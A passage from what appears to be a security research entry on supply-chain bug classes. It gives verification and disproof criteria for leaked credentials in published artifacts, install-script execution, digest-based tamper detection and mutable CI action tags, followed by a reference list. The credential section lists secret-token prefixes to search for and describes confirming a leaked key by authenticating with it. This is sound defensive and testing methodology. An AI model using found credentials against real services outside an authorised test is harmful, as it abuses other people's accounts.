Test procedure: record the dependency inventory for a clean build as the baseline, then introduce a known vulnerable package version and compare the build output and scanner findings against the baseline and against a patched version as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. A build that succeeds with a known vulnerable package and scanner findings shows the dependency flaw shipped.

*Disproof:* Refuted when a build that references a vulnerable package fails to include it or the scanner shows no vulnerability in the shipped artifact, so the dependency flaw did not ship. The distinguishing check is the scanner result for the vulnerable build versus the clean baseline.

**A leaked credential in a build artifact is a compromise only when the string extracted from the artifact authenticates successfully against the service it names - a valid token response, not a plausible-looking placeholder that the registry rejects.**

Extract candidate secrets from the artifact itself, not from the build log or the repository: unpack the published tarball, wheel, container layer, or downloaded binary, then grep the unpacked bytes for token patterns - npm_ and _authToken values, ghp_ and gho_ prefixes, AKIA, xoxb, glpat, base64 blobs assigned to a variable named token or password. For each candidate, prove it works by making one authenticated, read-only, non-mutating call to the named service with the candidate substituted for your own credential: npm whoami, git ls-remote against a repo you can read, gh api user, sts GetCallerIdentity, a Slack auth.test. The pass condition is a response body naming the credential's own identity - a username, an account id, an ARN - rather than a 401. That identity is the finding: it tells you whose access leaked and at what scope. Then run the negative control, which is what separates this from a grep hit on a test fixture: an identical-looking string from a public README must fail the same call, proving the call discriminates. Record the credential prefix, the file and offset inside the artifact, the identity returned, and the failing control.

*Disproof:* The claim is false when the candidate is rejected by the service - a 401 or an expired-token error is a placeholder, a documentation sample, or an already-revoked key, and reporting it as a live leak is the standard false positive here. It is also false when the only place the string appears is in a test fixture, an example file, or a fixture directory inside a source tree that is excluded from the published package, which is why the extraction target must be the shipped artifact rather than the repository. And it is false as an active compromise if the credential is scoped to an organization you are already authorized to test with a lower-privilege token of your own; in that case the correct claim is about scope hygiene rather than a stolen credential, and the report must say which account the token belonged to.

**An install-time execution finding requires the dependency's lifecycle script to actually run during the install you performed and to produce an observable effect you captured - a spawned process, a file written outside the package directory, or an outbound connection - not merely a postinstall entry existing in the published package.json.**

Read the package's scripts block from the tarball you unpacked, then install it in a sandbox you control and watch what happens. The life cycle order matters because it defines what you are looking at: preinstall, install, postinstall and prepare all fire as part of an ordinary install, with the ones after module extraction running after the package is in place. Instrument the sandbox before installing - a process-creation trace, a filesystem watcher on paths outside node_modules, and an egress log - then run the install and correlate. The pass condition is a captured effect tied to that install: a child process with the dependency's script as its parent, a file created in a directory the package should never write, a DNS or TCP event to a host that appears nowhere in the package's own documentation. Static presence of a postinstall script fails the test on its own, and so does a script whose body is a benign build step - many legitimate native modules compile on install, which is why the observable has to be an effect rather than the invocation. To separate malice from packaging necessity, install the same package at two adjacent versions and compare whether the script body and its effects changed between them; a new outbound destination in a patch release is a far stronger signal than a build step that has always been there.

*Disproof:* The claim is false if no lifecycle script executed during your install - because the install ran with --ignore-scripts, in a mode that suppresses them, or because the script's condition did not match your platform - and a script you never observed running proves nothing about execution. It is also false if the only effect was a compilation step confined to the package's own build directory producing the artifact the package documents it produces, which is normal packaging behaviour rather than a second delivery stage. And it is false where the observed outbound connection is to a registry or CDN the package's own dependency tree legitimately resolves at install time; trace the connection to a host that appears nowhere in the declared dependencies before treating it as exfiltration.

**A tampered dependency is proved by recomputing the digest of the bytes your build actually consumed and showing it differs from the digest recorded in the lockfile or published by the registry - a version diff alone never establishes this.**

Do the arithmetic. Take the artifact your build resolved - the file in the module cache, the unpacked directory, the fetched tarball - hash it, and compare against two independent references: the checksum your lockfile pins and the checksum the registry or checksum database serves for that version. Three outcomes, and only the third is a finding. Identical everywhere: the bytes you ran match what was published, so nothing was substituted on this path. Identical to the lockfile but the lockfile itself was regenerated after the compromise, or GONOSUMDB/GOPRIVATE or GOSUMDB=off disabled verification for that module: this is an integrity-verification gap, report it as such, and the evidence is the configuration, not a hash mismatch. Different: the bytes differ from both references, which is substitution, and the reportable artefacts are the two digests, the resolved version, the proxy or source URL the bytes came from, and the timestamp - because a proxy that can serve different content for the same version is precisely the stated property that makes this detectable. Confirm with a second fetch through a different proxy or direct from version control before reporting, to rule out a corrupted local cache.

*Disproof:* The claim is false if the recomputed digest matches the lockfile and the registry, since then the installed bytes are the published bytes and no substitution occurred on that path. It is also false if the version you flagged is simply newer than the one pinned - a version difference is an update decision, not evidence of tampering, and the digest is what settles it. And it is false as a compromise claim when the mismatch is confined to files the build never executes - a README, a test fixture, or a metadata file excluded from the install path - because the running code is unchanged; re-hash only the files actually loaded before reporting, and state which ones you excluded.

**An unpinned CI action or workflow reference is a demonstrable supply-chain exposure only when two resolutions of the same tag name yield different commit SHAs, proving the ref is mutable and the build's meaning changes without any change to your repository.**

The demonstration is a resolution diff, not a style preference. Take the tag the workflow references, resolve it twice through git ls-remote with a gap of hours or days, and compare the SHAs. Different SHAs for the same tag is the finding: the tag was moved, so the code your pipeline runs is not fixed by your repository, and the person who moved it needs only write access to the upstream repository. Where you cannot wait for a natural move, the honest framing is that this is a mutable-reference exposure with a stated mechanism rather than an observed change, and the report should say which of the two it is. Complete the picture by resolving the SHA each tag pointed at when it was first published through the marketplace or the repository's release history, so the reader can see how far the current ref has drifted from the reviewed one. Then state the blast radius precisely: which workflows in which repositories reference the tag, and whether each consumer repository would execute whatever the tag now resolves to on its next run. A tag pinned to a full-length commit SHA is immutable by comparison, which is why the recommendation is specific rather than stylistic.

*Disproof:* The claim is false when both resolutions return the same SHA, which means the ref was stable across the observation window - the exposure is real but the mutation was not observed, and the report must be worded as a mutable reference rather than as a demonstrated tag move. It is also false if the consumer already pins a full-length commit SHA and merely carries a comment naming a friendly tag, since the executed code is fixed. And it is false as an active compromise if the resolved commit's content matches the reviewed version and its signature verifies against the maintainer's key, since a moved ref that re-points at identical bytes changes nothing; verify the commit before reporting a supply-chain event rather than assuming one from the ref syntax.

## Impact

Not yet researched.

## Related Bug Classes

Not yet researched.

## References

- **ar5iv.labs.arxiv.org** (research)
  - <https://ar5iv.labs.arxiv.org/html/2603.12498>
- **blog.trailofbits.com** (research)
  - <https://blog.trailofbits.com/2025/09/24/supply-chain-attacks-are-exploiting-our-assumptions/>
- **cheatsheetseries.owasp.org** (writeup)
  - <https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html>
  - <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>
  - <https://cheatsheetseries.owasp.org/cheatsheets/Software_Supply_Chain_Security_Cheat_Sheet.html>
  - <https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html>
- **cwe.mitre.org** (taxonomy)
  - <https://cwe.mitre.org/data/definitions/1104.html>
  - <https://cwe.mitre.org/data/definitions/1357.html>
  - <https://cwe.mitre.org/data/definitions/494.html>
  - <https://cwe.mitre.org/data/definitions/506.html>
  - <https://cwe.mitre.org/data/definitions/798.html>
  - <https://cwe.mitre.org/data/definitions/829.html>
- **docs.github.com** (docs)
  - <https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions>
- **docs.npmjs.com** (writeup)
  - <https://docs.npmjs.com/cli/v11/using-npm/scripts>
- **elastic.co** (research)
  - <https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections>
- **flatt.tech** (writeup)
  - <https://flatt.tech/research/posts/poisoning-claude-code-one-github-issue-to-break-the-supply-chain/>
- **go.dev** (writeup)
  - <https://go.dev/ref/mod>
- **labs.watchtowr.com** (research)
  - <https://labs.watchtowr.com/8-million-requests-later-we-made-the-solarwinds-supply-chain-attack-look-amateur/>
- **securelist.com** (research)
  - <https://securelist.com/tr/payload-ransomware-via-group-policy/121335/>
  - <https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/>
- **slsa.dev** (docs)
  - <https://slsa.dev/spec/v1.0/>
  - <https://slsa.dev/spec/v1.2/threats>
- **stepsecurity.io** (writeup)
  - <https://www.stepsecurity.io/blog/introducing-deny-list-egress-policies-for-harden-runner>
- **unit42.paloaltonetworks.com** (research)
  - <https://unit42.paloaltonetworks.com/detecting-exposed-aws-iam-credentials/>
  - <https://unit42.paloaltonetworks.com/npm-supply-chain-attack/>
- **welivesecurity.com** (report)
  - <https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2025-q1-2026>
  - <https://www.welivesecurity.com/en/eset-research/eset-apt-activity-report-q4-2025-q1-2026/>
- **www.cisa.gov** (research)
  - <https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem>
- **www.nature.com** (research)
  - <https://www.nature.com/articles/s41598-026-68075-8_reference.pdf?error=cookies_not_supported&code=c440f38e-f257-459c-9107-976f082dc415>
- **www.reversinglabs.com** (research)
  - <https://www.reversinglabs.com/blog/crypto-gets-a-target-on-its-back>

Every item above is gated on >= 2 distinct publisher hosts (`wks/quality.py`, rule R1). Publisher diversity, not citation count, is what makes these corroborated.
